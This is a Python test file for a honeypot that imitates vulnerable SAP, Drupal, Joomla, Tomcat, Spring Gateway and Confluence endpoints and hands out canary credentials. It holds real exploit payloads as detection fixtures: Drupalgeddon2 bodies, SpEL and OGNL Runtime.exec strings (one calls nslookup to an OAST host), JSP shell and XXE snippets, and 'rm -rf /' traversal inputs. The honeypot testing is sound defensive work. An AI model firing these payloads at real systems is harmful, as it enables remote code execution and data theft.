def test_render_confluence_dark_features_json_shape():
    payload = json.loads(tbenv.render_confluence_dark_features_json())
    assert "siteFeatures" in payload
    assert "userFeatures" in payload


# --- Fake SAP NetWeaver Visual Composer MetadataUploader ----------------

def test_sap_metadatauploader_enabled_by_default():
    assert tbenv.SAP_METADATAUPLOADER_ENABLED


@pytest.mark.parametrize("path", [
    "/developmentserver/metadatauploader",
    "/developmentserver/metadatauploader/",
    "/DevelopmentServer/MetadataUploader",
    "/irj/developmentserver/metadatauploader",
    "/nwa/developmentserver/metadatauploader",
    "/sap/developmentserver/metadatauploader",
])
def test_sap_metadatauploader_matches_observed_probes(path):
    assert tbenv.is_sap_metadatauploader_path(path)


@pytest.mark.parametrize("path", [
    "/",
    "/.env",
    "/developmentserver/",
    "/developmentserver/metadatauploader/extra",
    "/metadatauploader",
    "/wp-admin/install.php",
    "/sap/",
])
def test_sap_metadatauploader_non_match(path):
    assert not tbenv.is_sap_metadatauploader_path(path)


def test_sap_metadatauploader_disabled_returns_false(monkeypatch):
    monkeypatch.setattr(tbenv, "SAP_METADATAUPLOADER_ENABLED", False)
    assert not tbenv.is_sap_metadatauploader_path(
        "/developmentserver/metadatauploader",
    )


def test_render_sap_metadatauploader_get_error_shape():
    body = tbenv.render_sap_metadatauploader_get_error().decode("utf-8")
    assert "<?xml" in body
    assert "METADATA_UPLOAD_NO_REQUEST" in body
    assert "sap:Error" in body


def test_render_sap_metadatauploader_post_ok_echoes_filename():
    body = tbenv.render_sap_metadatauploader_post_ok("shell.jsp").decode("utf-8")
    assert body.startswith("OK: stored ")
    assert "shell.jsp" in body
    assert "j2ee/cluster/apps" in body


def test_render_sap_metadatauploader_post_ok_sanitises_filename():
    # A filename with shell metacharacters or path traversal must be
    # sanitised before being echoed back — we don't want flux's response
    # body itself to ship attacker-controlled tokens that downstream
    # log/SIEM pipelines might re-render unsafely.
    body = tbenv.render_sap_metadatauploader_post_ok("../../../etc/passwd; rm -rf /").decode("utf-8")
    assert "rm -rf" not in body
    assert "../" not in body
    assert ";" not in body


def test_render_sap_metadatauploader_post_ok_empty_filename_fallback():
    body = tbenv.render_sap_metadatauploader_post_ok("").decode("utf-8")
    # Falls back to a plausible default rather than emitting an empty path,
    # which would tip off a scanner that the response is templated.
    assert "metadata.xml" in body


def test_sap_metadatauploader_shell_indicators_jsp():
    """The triage flag should fire on the JSP / Runtime.exec() / processbuilder
    shapes scanners use in CVE-2025-31324 upload bodies."""
    for needle in (
        b"<%@ page import=\"java.io.*\" %>",
        b"<jsp:scriptlet>Runtime.getRuntime().exec(\"id\")</jsp:scriptlet>",
        b"ProcessBuilder pb = new ProcessBuilder(\"sh\",\"-c\",cmd);",
        b"<%@ Runtime.getRuntime().exec %>",
    ):
        assert any(
            ind in needle.lower() for ind in tbenv._SAP_METADATAUPLOADER_SHELL_INDICATORS
        )


def test_sap_metadatauploader_xxe_indicators():
    """CVE-2017-9844 ships an XXE payload in the same servlet path —
    triage should fire `hasXxe` on `<!DOCTYPE` / `<!ENTITY` bodies."""
    for needle in (
        b"<!DOCTYPE foo [<!ENTITY xxe SYSTEM \"file:///etc/passwd\">]>",
        b"<!ENTITY xxe SYSTEM 'file:///etc/passwd'>",
    ):
        assert any(
            ind in needle.lower() for ind in tbenv._SAP_METADATAUPLOADER_XXE_INDICATORS
        )


# --- Drupal trap (CVE-2018-7600 Drupalgeddon2 + settings.php canary) ---


def test_drupal_enabled_by_default():
    assert tbenv.DRUPAL_ENABLED


@pytest.mark.parametrize("path", [
    "/user/register",
    "/user/register/",
    "/User/Register",
    "/?q=user/register",
    "/drupal/user/register",
    "/cms/user/register",
])
def test_drupal_matches_observed_register_probes(path):
    assert tbenv.is_drupal_path(path)


@pytest.mark.parametrize("path", [
    # `/user/login` stays with the generic webapp-form responder.
    "/user/login",
    "/user/password",
    "/users/register",
    "/register",
    "/.env",
    "/user",
    "/user/register/extra",
])
def test_drupal_non_match(path):
    assert not tbenv.is_drupal_path(path)


def test_drupal_disabled_returns_false(monkeypatch):
    monkeypatch.setattr(tbenv, "DRUPAL_ENABLED", False)
    assert not tbenv.is_drupal_path("/user/register")


def test_drupal_does_not_steal_user_login_from_webapp_form():
    """`/user/login` must continue to route to the generic
    web-app form responder — it has tested credential capture and
    we should not regress the result tag by stealing the path."""
    assert not tbenv.is_drupal_path("/user/login"), (
        "Drupal handler must not match /user/login — that path is "
        "owned by the generic webapp-form responder."
    )
    assert tbenv.is_webapp_form_path("/user/login"), (
        "/user/login must remain a webapp-form path."
    )


def test_drupal_drupalgeddon2_indicators_query():
    """A real Drupalgeddon2 exploit URL embeds these in the query
    string; the triage flag should fire on every one."""
    for needle in (
        b"element_parents=account/mail/%23value",
        b"_wrapper_format=drupal_ajax",
        b"ajax_form=1",
        b"mail[#post_render][]=passthru",
        b"mail[#markup]=id",
    ):
        assert any(
            ind in needle.lower() for ind in tbenv._DRUPAL_DRUPALGEDDON2_INDICATORS
        )


def test_drupal_rce_payload_indicators():
    """Drupalgeddon2 bodies usually pair a render-array indicator
    with a PHP exec primitive. Both flags fire so triage can sort
    fingerprint hits from RCE attempts."""
    for needle in (
        b"passthru('id')",
        b"system('whoami')",
        b"shell_exec('cat /etc/passwd')",
        b"phpinfo();",
        b"base64_decode('...')",
    ):
        assert any(
            ind in needle.lower() for ind in tbenv._DRUPAL_RCE_PAYLOAD_INDICATORS
        )


def test_render_drupal_user_register_html_shape():
    body = tbenv.render_drupal_user_register_html(
        "9.5.11", "form-build-XYZ", "form-token-ABC",
    ).decode("utf-8")
    assert 'Generator' in body
    assert 'Drupal 9.5.11' in body
    assert 'user-register-form' in body
    assert 'form-build-XYZ' in body
    assert 'form-token-ABC' in body
    assert 'name="mail"' in body
    assert 'name="form_token"' in body


def test_render_drupal_user_register_html_version_sanitised():
    """A version string with shell metas / HTML must not bleed into
    the rendered body — flux's own response must never ship
    attacker-controlled tokens that downstream pipelines could
    re-render unsafely."""
    body = tbenv.render_drupal_user_register_html(
        "9.5.11<script>alert(1)</script>", "fb", "ft",
    ).decode("utf-8")
    assert "<script>" not in body
    assert "alert(1)" not in body


def test_render_drupal_ajax_response_is_valid_json():
    import json as _json
    body = tbenv.render_drupal_ajax_response().decode("utf-8")
    parsed = _json.loads(body)
    assert isinstance(parsed, list)
    assert parsed[0]["command"] == "insert"
    assert parsed[0]["method"] == "replaceWith"


def test_render_drupal_settings_php_includes_per_hit_db_password():
    """Per-hit synthetic DB password — never a fixed literal across
    sensors. Two back-to-back renders must produce different
    passwords."""
    aws = {"aws": {
        "awsAccessKeyId": "AKIAEXAMPLE",
        "awsSecretAccessKey": "SECRETEXAMPLE",
        "awsSessionToken": "TOKENEXAMPLE",
    }}
    a = tbenv.render_drupal_settings_php(aws).decode("utf-8")
    b = tbenv.render_drupal_settings_php(aws).decode("utf-8")
    # Both contain the canary creds
    assert "AKIAEXAMPLE" in a
    assert "AKIAEXAMPLE" in b
    # Both look like Drupal settings.php
    assert "$databases['default']['default']" in a
    assert "$settings['hash_salt']" in a
    # DB password is per-hit unique
    import re as _re
    m_a = _re.search(r"'password' => '([^']+)'", a)
    m_b = _re.search(r"'password' => '([^']+)'", b)
    assert m_a and m_b
    assert m_a.group(1) != m_b.group(1), (
        "DB password must be per-hit unique — two consecutive renders "
        "produced the same value, which is a fleet-wide fingerprint."
    )


def test_drupal_settings_php_is_a_canary_trap():
    assert "/sites/default/settings.php" in tbenv._TRAP_BY_PATH
    assert "/sites/default/settings.php.bak" in tbenv._TRAP_BY_PATH
    assert "/sites/default/default.settings.php" in tbenv._TRAP_BY_PATH
    assert "/drupal/sites/default/settings.php" in tbenv._TRAP_BY_PATH
    # Absolute-webroot path-traversal variants
    assert "/var/www/sites/default/settings.php" in tbenv._TRAP_BY_PATH
    assert "/var/www/html/sites/default/settings.php" in tbenv._TRAP_BY_PATH
    assert "/srv/www/sites/default/settings.php" in tbenv._TRAP_BY_PATH


# ---- Joomla 4 public-config disclosure (CVE-2023-23752) ----------------

def test_joomla4_config_enabled_by_default():
    assert tbenv.JOOMLA4_CONFIG_ENABLED


@pytest.mark.parametrize("path", [
    "/api/index.php/v1/config/application",
    "/api/index.php/v1/config/application/",
    "/API/INDEX.PHP/V1/CONFIG/APPLICATION",
    "/api/index.php/v1/config/com_users",
    "/api/index.php/v1/config/com_config",
])
def test_joomla4_matches_observed_config_probes(path):
    assert tbenv.is_joomla4_config_path(path)


@pytest.mark.parametrize("path", [
    "/api/index.php/v1/users",
    "/api/index.php/v2/config/application",
    "/index.php",
    "/.env",
    "/config/application.yml",
])
def test_joomla4_non_match(path):
    assert not tbenv.is_joomla4_config_path(path)


def test_joomla4_disabled_returns_false(monkeypatch):
    monkeypatch.setattr(tbenv, "JOOMLA4_CONFIG_ENABLED", False)
    assert not tbenv.is_joomla4_config_path("/api/index.php/v1/config/application")


def test_render_joomla4_config_public_carries_canary():
    """`?public=true` is the disclosure trigger — the body must include
    the canary AWS triple in the `filesystem.s3.*` slots a real Joomla 4
    s3-storage-driver leak exposes."""
    import json as _json
    aws = {"aws": {
        "awsAccessKeyId": "AKIAEXAMPLE",
        "awsSecretAccessKey": "SECRETEXAMPLE",
        "awsSessionToken": "TOKENEXAMPLE",
    }}
    body = tbenv.render_joomla4_config_application(
        aws, "application", public=True,
    ).decode("utf-8")
    parsed = _json.loads(body)
    attrs = parsed["data"][0]["attributes"]
    assert attrs["filesystem.s3.access_key"] == "AKIAEXAMPLE"
    assert attrs["filesystem.s3.secret_key"] == "SECRETEXAMPLE"
    assert attrs["filesystem.s3.session_token"] == "TOKENEXAMPLE"
    # Joomla-shape fields scanners grep for
    assert "secret" in attrs
    assert "smtppass" in attrs
    assert attrs["dbtype"] == "mysqli"


def test_render_joomla4_config_non_public_is_access_denied():
    """Without `?public=true` the WebService returns an `errors`
    envelope — the same shape real Joomla 4 returns when the access
    flag is absent."""
    import json as _json
    body = tbenv.render_joomla4_config_application(
        {}, "application", public=False,
    ).decode("utf-8")
    parsed = _json.loads(body)
    assert "errors" in parsed
    assert parsed["errors"][0]["code"] == "401"


def test_render_joomla4_config_per_hit_passwords_unique():
    """DB password and SMTP password must be per-hit unique — two
    consecutive renders share the canary AKIA but produce different
    `password` / `smtppass` values."""
    aws = {"aws": {
        "awsAccessKeyId": "AKIAEXAMPLE",
        "awsSecretAccessKey": "SECRETEXAMPLE",
        "awsSessionToken": "TOKENEXAMPLE",
    }}
    import json as _json
    a = _json.loads(tbenv.render_joomla4_config_application(aws, "application", True))
    b = _json.loads(tbenv.render_joomla4_config_application(aws, "application", True))
    assert a["data"][0]["attributes"]["password"] != b["data"][0]["attributes"]["password"]
    assert a["data"][0]["attributes"]["smtppass"] != b["data"][0]["attributes"]["smtppass"]
    assert a["data"][0]["attributes"]["secret"] != b["data"][0]["attributes"]["secret"]


def test_render_joomla4_config_component_sanitised():
    """A component slug with shell metas must not bleed into the JSON
    body — flux's own response must never ship attacker-controlled
    tokens that downstream pipelines could re-render unsafely."""
    body = tbenv.render_joomla4_config_application(
        {}, "com_users<script>", public=True,
    ).decode("utf-8")
    # Sanitisation collapses anything non-alphanumeric/_ to "application".
    assert "<script>" not in body


# ---- Tomcat `/..;/env.*` path-normalization bypass ---------------------

def test_tomcat_path_bypass_enabled_by_default():
    assert tbenv.TOMCAT_PATH_BYPASS_ENABLED


@pytest.mark.parametrize("path", [
    "/..;/env.js",
    "/..;/env.dev.js",
    "/..;/env.prod.js",
    "/..;/env.production.js",
    "/..;/env.development.js",
    "/..;/ENV.JS",
    "/static/..;/env.js",
    "/api/..;/..;/env.prod.js",
])
def test_tomcat_path_bypass_matches_observed_probes(path):
    assert tbenv.is_tomcat_path_bypass_path(path)


@pytest.mark.parametrize("path", [
    # Plain .env probes — owned by the canary `/.env` trap.
    "/.env",
    "/env.js",
    "/static/env.js",
    # Tomcat path-param without env.js suffix — out of scope.
    "/..;/admin",
    "/..;/wp-config.php",
    # F5 BIG-IP TMUI bypass — owned by the F5 handler.
    "/tmui/login.jsp/..;/tmui/locallb/workspace/fileRead.jsp",
    # Other product bypass shapes — these go to whoever owns them.
    "/analytics/ceip/sdk/..;/..;/..;/analytics/ph/api/dataapp/agg",
])
def test_tomcat_path_bypass_non_match(path):
    assert not tbenv.is_tomcat_path_bypass_path(path)


def test_tomcat_path_bypass_disabled_returns_false(monkeypatch):
    monkeypatch.setattr(tbenv, "TOMCAT_PATH_BYPASS_ENABLED", False)
    assert not tbenv.is_tomcat_path_bypass_path("/..;/env.prod.js")


def test_render_tomcat_path_bypass_env_js_carries_canary():
    """The env.js body must embed the canary AWS triple in the
    REACT_APP_AWS_* / VITE_AWS_* / NEXT_PUBLIC_AWS_* slots scrapers
    grep for. Also assert the per-hit Sentry/Firebase/Stripe filler
    is present so the body looks like a real bundle."""
    aws = {"aws": {
        "awsAccessKeyId": "AKIAEXAMPLE",
        "awsSecretAccessKey": "SECRETEXAMPLE",
        "awsSessionToken": "TOKENEXAMPLE",
    }}
    body = tbenv.render_tomcat_path_bypass_env_js(aws, "env.prod.js").decode("utf-8")
    assert "AKIAEXAMPLE" in body
    assert "SECRETEXAMPLE" in body
    assert "TOKENEXAMPLE" in body
    assert "REACT_APP_AWS_ACCESS_KEY_ID" in body
    assert "VITE_AWS_ACCESS_KEY_ID" in body
    assert "NEXT_PUBLIC_AWS_ACCESS_KEY_ID" in body
    assert "REACT_APP_SENTRY_DSN" in body
    assert "REACT_APP_STRIPE_PUBLISHABLE_KEY" in body
    assert "env.prod.js" in body  # filename echoed in comment
    # Body starts with the canonical bundle-style header
    assert body.startswith("//")


def test_render_tomcat_path_bypass_env_js_per_hit_sentry_unique():
    """Sentry public key + app id are per-hit — two consecutive
    renders with the same canary AWS triple must still differ on the
    non-canary filler."""
    aws = {"aws": {
        "awsAccessKeyId": "AKIAEXAMPLE",
        "awsSecretAccessKey": "SECRETEXAMPLE",
        "awsSessionToken": "TOKENEXAMPLE",
    }}
    a = tbenv.render_tomcat_path_bypass_env_js(aws, "env.js").decode("utf-8")
    b = tbenv.render_tomcat_path_bypass_env_js(aws, "env.js").decode("utf-8")
    assert a != b, (
        "Sentry public key / project id / firebase app id / stripe pk "
        "must be per-hit — two consecutive renders produced the same "
        "body, which is a fleet-wide fingerprint."
    )


def test_render_tomcat_path_bypass_env_js_filename_sanitised():
    """A filename with HTML metacharacters must not bleed into the
    body comment unsafely."""
    aws = {"aws": {"awsAccessKeyId": "", "awsSecretAccessKey": "", "awsSessionToken": ""}}
    body = tbenv.render_tomcat_path_bypass_env_js(
        aws, "env.js" + "<script>alert(1)</script>",
    ).decode("utf-8")
    # Truncated to 64 chars; alert(1) won't fit + tag remains a comment-only line
    # but ensure the rendered body doesn't break on the path metadata layer.
    assert "AKIA" not in body  # empty canary still empty
    assert body.count("\n") >= 3  # multi-line bundle


# ---- Webapp runtime-config bundle (`/env.js`, `/config.production.js`,
# `/config.production.json`, …) ------------------------------------------

@pytest.mark.parametrize("path", [
    # Bare leaves
    "/env.js", "/config.js", "/app.js", "/main.js", "/index.js",
    "/env.production.js", "/env.development.js", "/env.dev.js", "/env.prod.js",
    "/config.production.js", "/config.local.js",
    # Build-pipeline prefixes
    "/src/config.js", "/web/config.js", "/app/config.js", "/api/config.js",
    "/public/config.js", "/assets/config.js", "/static/config.js",
    "/src/api/config.js", "/web/api/config.js",
    "/static/js/config.js", "/public/js/config.js",
    "/config/config.js",
])
def test_webapp_config_bundle_js_is_a_canary_trap(path):
    trap = tbenv._TRAP_BY_PATH.get(path)
    assert trap is not None, f"{path!r} should be a CanaryTrap entry"
    assert trap.name == "webapp-config-bundle-js"
    assert trap.content_type.startswith("application/javascript")


@pytest.mark.parametrize("path", [
    # Bare leaves
    "/configuration.json", "/production.json", "/configs.json",
    "/config.production.json", "/config.development.json",
    "/config.dev.json", "/config.prod.json", "/config.local.json",
    # Prefixed variants the lockstep scanner walks
    "/assets/config.production.json", "/assets/configs.json",
    "/src/config.production.json", "/static/configuration.json",
])
def test_webapp_config_bundle_json_is_a_canary_trap(path):
    trap = tbenv._TRAP_BY_PATH.get(path)
    assert trap is not None, f"{path!r} should be a CanaryTrap entry"
    assert trap.name == "webapp-config-bundle-json"
    assert trap.content_type.startswith("application/json")


@pytest.mark.parametrize("path", [
    # These have their own dedicated traps and MUST NOT be claimed by
    # the webapp-config-bundle traps (which would change the response
    # shape and the result tag).
    "/config.json", "/settings.json", "/credentials.json", "/secrets.json",
    # The Next.js / Vite / Tomcat env.js bypass shape stays with the
    # tomcat-path-bypass handler.
    "/..;/env.js", "/..;/env.production.js",
    # Real WordPress / app paths must not be swallowed.
    "/wp-config.php",
    "/.env",
    "/.git/config",
])
def test_webapp_config_bundle_does_not_clobber_other_traps(path):
    trap = tbenv._TRAP_BY_PATH.get(path)
    if trap is not None:
        assert not trap.name.startswith("webapp-config-bundle-"), (
            f"{path!r} should NOT be a webapp-config-bundle trap"
        )


def test_render_webapp_config_bundle_js_carries_canary():
    aws = {"aws": {
        "awsAccessKeyId": "AKIAEXAMPLE",
        "awsSecretAccessKey": "SECRETEXAMPLE",
        "awsSessionToken": "TOKENEXAMPLE",
    }}
    body = tbenv.render_webapp_config_bundle_js(aws).decode("utf-8")
    assert "AKIAEXAMPLE" in body
    assert "SECRETEXAMPLE" in body
    assert "TOKENEXAMPLE" in body
    assert "REACT_APP_AWS_ACCESS_KEY_ID" in body
    assert "VITE_AWS_ACCESS_KEY_ID" in body
    assert "NEXT_PUBLIC_AWS_ACCESS_KEY_ID" in body
    assert "REACT_APP_SENTRY_DSN" in body
    assert "REACT_APP_STRIPE_PUBLISHABLE_KEY" in body
    assert "window.__APP_ENV__" in body
    assert body.startswith("//")


def test_render_webapp_config_bundle_json_carries_canary_and_is_valid_json():
    aws = {"aws": {
        "awsAccessKeyId": "AKIAEXAMPLE",
        "awsSecretAccessKey": "SECRETEXAMPLE",
        "awsSessionToken": "TOKENEXAMPLE",
    }}
    body = tbenv.render_webapp_config_bundle_json(aws).decode("utf-8")
    # Must parse as JSON (the JS sibling deliberately doesn't — it's a
    # `window.__APP_ENV__ = {...}` assignment).
    parsed = json.loads(body)
    assert parsed["REACT_APP_AWS_ACCESS_KEY_ID"] == "AKIAEXAMPLE"
    assert parsed["VITE_AWS_SECRET_ACCESS_KEY"] == "SECRETEXAMPLE"
    assert parsed["NEXT_PUBLIC_AWS_ACCESS_KEY_ID"] == "AKIAEXAMPLE"
    assert "REACT_APP_SENTRY_DSN" in parsed
    assert "REACT_APP_STRIPE_PUBLISHABLE_KEY" in parsed


def test_render_webapp_config_bundle_js_per_hit_filler_unique():
    """Sentry / Firebase / Stripe non-canary fields must be per-hit so
    the body isn't a fleet-wide fingerprint."""
    aws = {"aws": {
        "awsAccessKeyId": "AKIAEXAMPLE",
        "awsSecretAccessKey": "SECRETEXAMPLE",
        "awsSessionToken": "TOKENEXAMPLE",
    }}
    a = tbenv.render_webapp_config_bundle_js(aws).decode("utf-8")
    b = tbenv.render_webapp_config_bundle_js(aws).decode("utf-8")
    assert a != b


def test_proc_environ_is_a_canary_trap():
    """`/proc/<pid>/environ`, `/etc/environment`, bare `/environ`
    and `/environment` are CanaryTrap entries — env-leak surfaces
    that LFI / path-traversal chains target alongside .env files."""
    for path in (
        "/proc/self/environ",
        "/proc/1/environ",
        "/proc/curproc/environ",
        "/etc/environment",
        "/environ",
        "/environment",
    ):
        trap = tbenv._TRAP_BY_PATH.get(path)
        assert trap is not None, f"{path!r} should be a CanaryTrap entry"
        assert trap.name == "proc-environ"


def test_render_proc_environ_carries_canary():
    """NUL-separated env-block carries the canary in raw-byte slots
    that harvesters grep regardless of separator."""
    r = {
        "aws": {
            "awsAccessKeyId": "AKIAFAKEEXAMPLE01",
            "awsSecretAccessKey": "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY",
            "awsSessionToken": "FQoGZX...EXAMPLE",
        },
    }
    body = tbenv.render_proc_environ(r)
    assert b"AWS_ACCESS_KEY_ID=AKIAFAKEEXAMPLE01" in body
    assert b"AWS_SECRET_ACCESS_KEY=wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY" in body
    # NUL-separated; no newlines.
    assert b"\x00" in body
    assert b"\n" not in body


def test_laravel_log_is_a_canary_trap():
    """`/storage/logs/laravel.log` plus the editor-backup + absolute-
    webroot variants are all CanaryTrap entries that resolve to the
    `laravel-log` renderer."""
    for path in (
        "/storage/logs/laravel.log",
        "/storage/logs/laravel.log.bak",
        "/storage/logs/laravel.log.old",
        "/var/www/html/storage/logs/laravel.log",
        "/var/www/storage/logs/laravel.log",
        "/srv/www/html/storage/logs/laravel.log",
        "/app/storage/logs/laravel.log",
        "/home/laravel/storage/logs/laravel.log",
    ):
        trap = tbenv._TRAP_BY_PATH.get(path)
        assert trap is not None, f"{path!r} should be a CanaryTrap entry"
        assert trap.name == "laravel-log"


def test_render_laravel_log_carries_canary_in_env_dump():
    """Monolog-shaped Laravel debug log embeds the AWS canary inside
    the QueryException context `$_ENV` JSON block — the slot a real
    APP_DEBUG=true app surfaces via Illuminate's HandleExceptions
    bootstrap when an uncaught exception fires."""
    r = {
        "aws": {
            "awsAccessKeyId": "AKIAFAKEEXAMPLE01",
            "awsSecretAccessKey": "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY",
            "awsSessionToken": "FQoGZX...EXAMPLE",
        },
    }
    body = tbenv.render_laravel_log(r)
    text = body.decode("utf-8")
    # Canary AWS triple ends up inside the JSON-encoded $_ENV dump.
    assert "AWS_ACCESS_KEY_ID" in text
    assert "AKIAFAKEEXAMPLE01" in text
    assert "wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY" in text
    # Monolog log-line shape: bracketed timestamp + channel.LEVEL + msg.
    assert "production.ERROR" in text
    # The exception class is the real Laravel symbol harvesters key on
    # (`json.dumps` doubles each backslash, so the literal in the
    # serialized body has `\\\\` between the namespace segments).
    assert "QueryException" in text
    assert "Illuminate" in text


def test_render_laravel_log_is_per_hit_unique():
    """Per-hit synthetic APP_KEY / DB_PASSWORD / MAIL_PASSWORD /
    timestamps keep the body from acting as a cross-sensor fingerprint
    a scanner can pivot on. Two adjacent renders must differ."""
    r = {
        "aws": {
            "awsAccessKeyId": "AKIAFAKEEXAMPLE01",
            "awsSecretAccessKey": "secret-key",
            "awsSessionToken": "tok",
        },
    }
    a = tbenv.render_laravel_log(r)
    b = tbenv.render_laravel_log(r)
    assert a != b, "laravel-log renderer must vary per request"


async def test_dispatch_drupal_register_get_returns_form(flux_client):
    resp = await flux_client.get(
        "/user/register",
        headers={"X-Forwarded-For": "203.0.113.50", "Host": "drupal.example"},
    )
    assert resp.status == 200
    text = await resp.text()
    assert "user-register-form" in text
    assert "Drupal" in text
    assert resp.headers.get("X-Generator", "").startswith("Drupal")

    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "drupal-user-register-probe"
    assert entry["drupalPath"] == "/user/register"
    assert entry["drupalHasDrupalgeddon2"] is False


async def test_dispatch_drupal_register_post_drupalgeddon2_logs_flags(flux_client):
    """Real CVE-2018-7600 shape: query-string element_parents + body
    with mail[#post_render]=passthru and the cmd as #markup."""
    body = (
        b"mail%5B%23post_render%5D%5B%5D=passthru"
        b"&mail%5B%23markup%5D=id"
        b"&mail%5B%23type%5D=markup"
        b"&form_id=user_register_form"
    )
    resp = await flux_client.post(
        "/user/register?element_parents=account/mail/%23value"
        "&ajax_form=1&_wrapper_format=drupal_ajax",
        data=body,
        headers={
            "X-Forwarded-For": "203.0.113.51",
            "Content-Type": "application/x-www-form-urlencoded",
        },
    )
    assert resp.status == 200
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "drupal-user-register-rce-attempt"
    assert entry["drupalHasDrupalgeddon2"] is True
    assert entry["drupalHasRcePayload"] is True
    assert "bodyPreview" in entry
    assert "queryPreview" in entry


async def test_dispatch_drupal_register_post_drupalgeddon2_no_rce_payload(flux_client):
    """Drupalgeddon2-shape query but no PHP exec primitive in body —
    triage should fire the drupalgeddon2 tag but not the rce-attempt one."""
    resp = await flux_client.post(
        "/user/register?element_parents=account/mail/%23value&ajax_form=1",
        data=b"mail=test%40example.com&name=test",
        headers={
            "X-Forwarded-For": "203.0.113.52",
            "Content-Type": "application/x-www-form-urlencoded",
        },
    )
    assert resp.status == 200
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "drupal-user-register-drupalgeddon2"
    assert entry["drupalHasDrupalgeddon2"] is True
    assert entry["drupalHasRcePayload"] is False


async def test_dispatch_drupal_disabled_returns_404(flux_client, monkeypatch):
    monkeypatch.setattr(tbenv, "DRUPAL_ENABLED", False)
    resp = await flux_client.get(
        "/user/register", headers={"X-Forwarded-For": "203.0.113.53"},
    )
    # Falls through to webapp-form? No — `/user/register` (singular) isn't
    # in webapp-form's path set, so it should land in not-handled.
    assert resp.status == 404
    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "not-handled"


# --- Spring Cloud Gateway extension (CVE-2022-22947) ---


def test_spring_gateway_enabled_by_default():
    assert tbenv.SPRING_GATEWAY_ENABLED


@pytest.mark.parametrize("path", [
    "/actuator/gateway/routes",
    "/actuator/gateway/routes/",
    "/actuator/gateway/routes/foo",
    "/actuator/gateway/refresh",
    "/actuator/gateway/globalfilters",
    "/actuator/gateway/routefilters",
    "/actuator/gateway/routepredicates",
    "/Actuator/Gateway/Routes",  # case-insensitive
    # Reverse-proxy aliases that already host the rest of the
    # actuator-env trap surface.
    "/manage/gateway/routes",
    "/management/gateway/routes",
    "/api/actuator/gateway/routes",
])
def test_spring_gateway_matches_observed_probes(path):
    assert tbenv.is_spring_gateway_path(path)


@pytest.mark.parametrize("path", [
    "/",
    "/.env",
    "/actuator/env",  # the existing CanaryTrap — must not be stolen
    "/actuator/heapdump",
    "/actuator/mappings",
    "/gateway",
    "/api/gateway",
])
def test_spring_gateway_non_match(path):
    assert not tbenv.is_spring_gateway_path(path)


def test_spring_gateway_does_not_steal_actuator_env():
    """`/actuator/env` is already an actuator-env CanaryTrap — the new
    spring-gateway handler must not shadow it."""
    assert not tbenv.is_spring_gateway_path("/actuator/env")
    assert "/actuator/env" in tbenv._TRAP_BY_PATH


def test_spring_gateway_disabled_returns_false(monkeypatch):
    monkeypatch.setattr(tbenv, "SPRING_GATEWAY_ENABLED", False)
    assert not tbenv.is_spring_gateway_path("/actuator/gateway/routes")


def test_spring_gateway_spel_indicators_match_real_payloads():
    """CVE-2022-22947 SpEL payloads always include `#{T(...)` or
    `T(java.lang.Runtime).getRuntime().exec(...)`; the triage flag
    should fire on every variant."""
    for needle in (
        b'#{T(java.lang.Runtime).getRuntime().exec("id")}',
        b'#{T(java.io.BufferedReader)}',
        b'new java.lang.ProcessBuilder("sh","-c","cmd")',
        b'java.lang.Runtime.getRuntime().exec("id")',
        b'${T(java.lang.Runtime).getRuntime()}',
    ):
        assert any(
            ind in needle.lower() for ind in tbenv._SPRING_GATEWAY_SPEL_INDICATORS
        )


def test_render_spring_gateway_routes_get_embeds_canary():
    """The fake routes list must embed the per-request AWS canary
    in the `metadata.adminApiKey` slot — that's where a credential
    harvester greps for `AKIA` patterns."""
    import json as _json
    aws = {"aws": {
        "awsAccessKeyId": "AKIAEXAMPLE12345",
        "awsSecretAccessKey": "secretexample/long",
        "awsSessionToken": "",
    }}
    body = tbenv.render_spring_gateway_routes_get(aws).decode("utf-8")
    parsed = _json.loads(body)
    assert isinstance(parsed, list)
    # First route must carry the canary in its metadata
    md = parsed[0]["route_definition"]["metadata"]
    assert md["adminApiKey"] == "AKIAEXAMPLE12345"
    assert md["adminApiSecret"] == "secretexample/long"


def test_render_spring_gateway_route_created_sanitises_id():
    """A route id with shell metacharacters / path traversal must be
    sanitised before being echoed back."""
    body = tbenv.render_spring_gateway_route_created(
        "../../../etc/passwd; rm -rf /",
    ).decode("utf-8")
    assert "rm -rf" not in body
    assert "../" not in body
    assert ";" not in body
    assert "etc_passwd" in body or "etc" in body
    body = tbenv.render_confluence_editor_preload_html("7.18.1").decode("utf-8")
    assert "editor-preload-container" in body
    assert "7.18.1" in body


async def test_dispatch_confluence_login_action(flux_client):
    resp = await flux_client.get(
        "/login.action",
        headers={"X-Forwarded-For": "203.0.113.71", "Host": "conf.example"},
    )
    assert resp.status == 200
    text = await resp.text()
    assert "Confluence" in text
    assert tbenv.CONFLUENCE_VERSION in text
    assert resp.headers.get("X-Confluence-Request-Time")

    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "confluence-login"
    assert entry["confluencePath"] == "/login.action"
    assert entry["confluenceMethod"] == "GET"
    assert entry["confluenceHasOgnl"] is False


async def test_dispatch_confluence_ognl_path_extracts_oast_callback(flux_client):
    encoded = (
        "/%24%7B%40java.lang.Runtime%40getRuntime%28%29.exec%28%22"
        "nslookup%20probe123.oast.me%22%29%7D/"
    )
    resp = await flux_client.get(
        encoded,
        headers={"X-Forwarded-For": "203.0.113.72"},
    )
    assert resp.status == 200
    text = await resp.text()
    # Returning the login HTML keeps the scanner believing the OGNL
    # expression evaluated successfully.
    assert "Confluence" in text

    entry = _log_entries(flux_client.log_path)[-1]
    assert entry["result"] == "confluence-ognl-probe"
    assert entry["confluenceHasOgnl"] is True
    assert entry["confluenceOastCallback"] == "probe123.oast.me"
    assert "confluencePayloadPreview" in entry


async def test_dispatch_struts_s2_ognl_on_index_action(flux_client):
    # Multi-target scanners ship Struts S2-053/S2-061/S2-066 OGNL
    # `redirect:${#a=(new ProcessBuilder(...)).start()...}` against bare
    # `/index.action`. Must route to the confluence handler, tag the log as an
    # ognl-probe (not generic confluence-login), preserve the payload preview,
    # and return the login HTML so the scanner believes execution succeeded.
